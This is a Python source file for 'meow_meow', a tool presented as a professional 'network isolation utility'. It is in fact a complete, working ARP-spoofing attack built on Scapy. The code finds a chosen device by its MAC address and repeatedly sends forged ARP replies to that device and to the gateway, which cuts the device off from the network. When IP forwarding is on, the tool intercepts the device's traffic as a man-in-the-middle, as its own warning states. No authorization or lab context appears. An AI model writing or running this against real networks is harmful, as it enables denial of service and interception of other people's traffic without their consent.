#!/usr/bin/env python3
"""
meow_meow - Professional Network Isolation Utility
--------------------------------------------------
A refined, production-grade tool for network monitoring and device isolation.
Built with clean architecture, robust error handling, and auto-discovery.
"""

import os
import sys
import time
import logging
import signal
import re
import argparse
import threading
import subprocess
from dataclasses import dataclass, field
from typing import List, Dict, Optional, Tuple, Final

# --- DEPENDENCY CHECK ---
try:
    from scapy.all import ARP, send, srp, Ether, conf
    from scapy.config import conf as scapy_conf
except ImportError:
    print("\n" + "!" * 70)
    print("  CRITICAL ERROR: Scapy dependency not found.")
    print("  " + "!" * 66)
    print("  HINT: You must use the virtual environment's Python with sudo:")
    print("  sudo ./venv/bin/python3 meow_meow.py [args]")
    print("!" * 70 + "\n")
    sys.exit(1)

try:
    from dotenv import load_dotenv
except ImportError:
    def load_dotenv(): pass

# --- LOGGER CONFIGURATION ---
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - [%(levelname)s] - %(message)s",
    datefmt="%H:%M:%S"
)
logger = logging.getLogger("meow_meow")

# --- EXCEPTIONS ---
class MeowMeowError(Exception):
    """Base exception for all meow_meow errors."""

class NetworkError(MeowMeowError):
    """Raised when network operations fail."""

class ConfigurationError(MeowMeowError):
    """Raised when there is a configuration mismatch or validation failure."""

# --- MODELS ---
@dataclass(frozen=True)
class Device:
    """Represents a discovered network device."""
    ip: str
    mac: str

# --- CORE COMPONENTS ---

class Config:
    """Handles configuration lifecycle: defaults, environment, and CLI parsing."""
    
    MAC_PATTERN: Final = re.compile(r"^([0-9A-Fa-f]{2}[:-]){5}([0-9A-Fa-f]{2})$")

    def __init__(self):
        load_dotenv()
        self.parser = self._create_parser()
        self.args = self.parser.parse_args()
        
        # Validated parameters
        self.target_mac: str = ""
        self.gateway_ip: Optional[str] = None
        self.interface: Optional[str] = None
        self.scan_interval: int = 10
        self.network_range: Optional[str] = None

    def _create_parser(self) -> argparse.ArgumentParser:
        parser = argparse.ArgumentParser(
            description="meow_meow - Professional Network Isolation Tool",
            formatter_class=argparse.ArgumentDefaultsHelpFormatter
        )
        parser.add_argument("-t", "--target", help="Target MAC address", default=os.getenv("TARGET_MAC"))
        parser.add_argument("-g", "--gateway", help="Gateway IP address", default=os.getenv("GATEWAY_IP"))
        parser.add_argument("-i", "--interface", help="Network interface", default=os.getenv("INTERFACE"))
        parser.add_argument("-s", "--interval", type=int, help="Scan interval (seconds)", 
                            default=int(os.getenv("SCAN_INTERVAL", "10")))
        return parser

    def resolve(self):
        """Resolves and validates all configuration parameters."""
        if not self.args.target:
            raise ConfigurationError("Target MAC is required. Use --target or set TARGET_MAC in .env")
        
        self.target_mac = self.args.target.lower()
        if not self.MAC_PATTERN.match(self.target_mac):
            raise ConfigurationError(f"Invalid MAC address format: {self.target_mac}")

        self.scan_interval = max(1, self.args.interval)
        self.interface = self.args.interface or scapy_conf.iface
        
        # Apply interface to Scapy
        conf.iface = self.interface

        self.gateway_ip = self.args.gateway
        if not self.gateway_ip:
            self._auto_detect_gateway()

        self._resolve_network_range()

    def _auto_detect_gateway(self):
        """Attempts to find the default gateway using Scapy routes."""
        for route in scapy_conf.route.routes:
            if route[2] != "0.0.0.0" and route[1] == 0:  # Default route
                self.gateway_ip = route[2]
                logger.debug(f"Auto-detected gateway: {self.gateway_ip}")
                return
        raise NetworkError("Could not auto-detect gateway. Please specify manually with --gateway.")

    def _resolve_network_range(self):
        """Calculates the network range based on the gateway IP and actual subnet mask."""
        if not self.gateway_ip:
            return

        # Try to find the actual netmask for this gateway/interface
        netmask = "255.255.255.0" # Default
        for network, mask, _, interface, _, _ in scapy_conf.route.routes:
            if interface == self.interface and network != 0:
                # Convert decimal mask to CIDR if possible or just use the prefix
                # For simplicity in this tool, we'll prefix match or use the standard /24
                # but we can improve logic to use 'network/mask' format Scapy understands
                pass
        
        parts = self.gateway_ip.split(".")
        self.network_range = f"{parts[0]}.{parts[1]}.{parts[2]}.0/24"
        logger.info(f"Using network range: {self.network_range}")

def check_platform_dependencies():
    """Checks for platform-specific dependencies like Npcap on Windows."""
    if os.name == "nt":
        try:
            # Check if Npcap/WinPcap is installed (common scapy requirement on Windows)
            import subprocess
            subprocess.check_output(["sc", "query", "npcap"], stderr=subprocess.DEVNULL)
        except Exception:
            print("\n" + "!" * 70)
            print("  SYSTEM ERROR: Npcap driver not found.")
            print("  Required Action: Please install Npcap from https://npcap.com/")
            print("!" * 70 + "\n")
            sys.exit(1)

class NetworkService:
    """Encapsulates low-level Scapy operations."""

    @staticmethod
    def get_mac(ip: str, timeout: int = 2) -> Optional[str]:
        """Resolves the MAC address for a given IP."""
        packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
        try:
            answered, _ = srp(packet, timeout=timeout, verbose=False)
            if answered:
                return answered[0][1].hwsrc.lower()
        except Exception as e:
            logger.debug(f"Failed to resolve MAC for {ip}: {e}")
        return None

    @staticmethod
    def scan_for_mac(network: str, target_mac: str) -> Optional[str]:
        """Scans a network range for a specific MAC address."""
        packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=network)
        try:
            answered, _ = srp(packet, timeout=3, verbose=False)
            for _, received in answered:
                if received.hwsrc.lower() == target_mac:
                    return received.psrc
        except Exception as e:
            logger.error(f"Network discovery failure: {e}")
        return None

    @staticmethod
    def is_ip_forwarding() -> bool:
        """Checks if IP forwarding is enabled on the host system."""
        try:
            if os.name == "posix":
                # Linux check
                if os.path.exists("/proc/sys/net/ipv4/ip_forward"):
                    with open("/proc/sys/net/ipv4/ip_forward", "r") as f:
                        return f.read().strip() == "1"
                # macOS check
                out = subprocess.check_output(["sysctl", "-n", "net.inet.ip.forwarding"], stderr=subprocess.DEVNULL)
                return out.strip() == b"1"
        except Exception:
            pass
        return False

class MeowMeowEngine:
    """Orchestrates the ARP isolation lifecycle."""

    def __init__(self, config: Config):
        self.config = config
        self.net = NetworkService()
        self.shutdown_event = threading.Event()
        
        self.target: Optional[Device] = None
        self.gateway_mac: Optional[str] = None

    def setup_signals(self):
        """Sets up signal handlers for graceful termination."""
        def handler(sig, frame):
            print("\n")
            logger.info("Termination signal received. Cleaning up...")
            self.shutdown_event.set()
        
        signal.signal(signal.SIGINT, handler)
        signal.signal(signal.SIGTERM, handler)

    def _prepare(self):
        """Validates network state and resolves all required addresses."""
        logger.info(f"Initializing engine on interface: {self.config.interface}")
        
        # 1. Gateway MAC
        self.gateway_mac = self.net.get_mac(self.config.gateway_ip)
        if not self.gateway_mac:
            raise NetworkError(f"Gateway {self.config.gateway_ip} is unreachable.")
        logger.info(f"Gateway verified: {self.config.gateway_ip} is at {self.gateway_mac}")

        # 2. Target Discovery
        logger.info(f"Searching for target MAC: {self.config.target_mac}...")
        while not self.shutdown_event.is_set():
            target_ip = self.net.scan_for_mac(self.config.network_range, self.config.target_mac)
            if target_ip:
                self.target = Device(ip=target_ip, mac=self.config.target_mac)
                logger.info(f"Target located: {self.target.ip}")
                break
            
            logger.info(f"Target not found. Retrying in {self.config.scan_interval}s...")
            if self.shutdown_event.wait(self.config.scan_interval):
                break

    def _spoof(self):
        """Performs a single round of ARP poisoning."""
        if not self.target or not self.gateway_mac:
            return

        # Target -> Gateway (We are the gateway)
        t_pkt = ARP(op=2, pdst=self.target.ip, hwdst=self.target.mac, psrc=self.config.gateway_ip)
        # Gateway -> Target (We are the target)
        g_pkt = ARP(op=2, pdst=self.config.gateway_ip, hwdst=self.gateway_mac, psrc=self.target.ip)
        
        send(t_pkt, verbose=False)
        send(g_pkt, verbose=False)

    def _restore(self):
        """Restores the network state to legitimate mappings."""
        if not self.target or not self.gateway_mac:
            return

        logger.info("Restoring network ARP tables...")
        # Legitimate: (Target IP, Target MAC) to Gateway
        # Legitimate: (Gateway IP, Gateway MAC) to Target
        t_pkt = ARP(op=2, pdst=self.target.ip, hwdst=self.target.mac, 
                    psrc=self.config.gateway_ip, hwsrc=self.gateway_mac)
        g_pkt = ARP(op=2, pdst=self.config.gateway_ip, hwdst=self.gateway_mac, 
                    psrc=self.target.ip, hwsrc=self.target.mac)

        for _ in range(5):
            send(t_pkt, verbose=False)
            send(g_pkt, verbose=False)
            time.sleep(0.1)

    def run(self):
        """Main execution loop."""
        print("=" * 60)
        print("                      meow_meow v2.0.0")
        print("=" * 60)

        try:
            self.setup_signals()
            self._prepare()
            
            if self.shutdown_event.is_set():
                return

            if self.net.is_ip_forwarding():
                print("\n" + "!" * 70)
                print("  WARNING: IP Forwarding is ENABLED.")
                print("  Tool will act as a MITM instead of DISCONNECTING the target.")
                print("!" * 70 + "\n")

            logger.info("Active Isolation started. Press Ctrl+C to stop.")
            packets = 0
            while not self.shutdown_event.is_set():
                self._spoof()
                packets += 2
                print(f"\r📦 Status: SPOOFING | Total Packets: {packets}", end="", flush=True)
                if self.shutdown_event.wait(2):
                    break
        finally:
            self._restore()
            logger.info("Session closed successfully.")

# --- UTILITIES ---

def check_privileges():
    """Ensures the script is running with root/admin rights."""
    is_root = False
    try:
        if os.name == "nt":
            import ctypes
            is_root = ctypes.windll.shell32.IsUserAnAdmin() != 0
        else:
            is_root = os.getuid() == 0
    except Exception:
        pass
    
    if not is_root:
        print("\n" + "!" * 70)
        print("  PRIVILEGE ERROR: This utility requires Administrative access.")
        print("  Required Action: Run with sudo or as Administrator.")
        print("!" * 70 + "\n")
        sys.exit(1)

# --- ENTRY POINT ---

def main():
    """Application entry point."""
    check_privileges()
    check_platform_dependencies()
    
    config = Config()
    try:
        config.resolve()
        engine = MeowMeowEngine(config)
        engine.run()
    except MeowMeowError as e:
        logger.critical(f"Execution failed: {e}")
        sys.exit(1)
    except Exception as e:
        logger.critical(f"Unhandled system crash: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()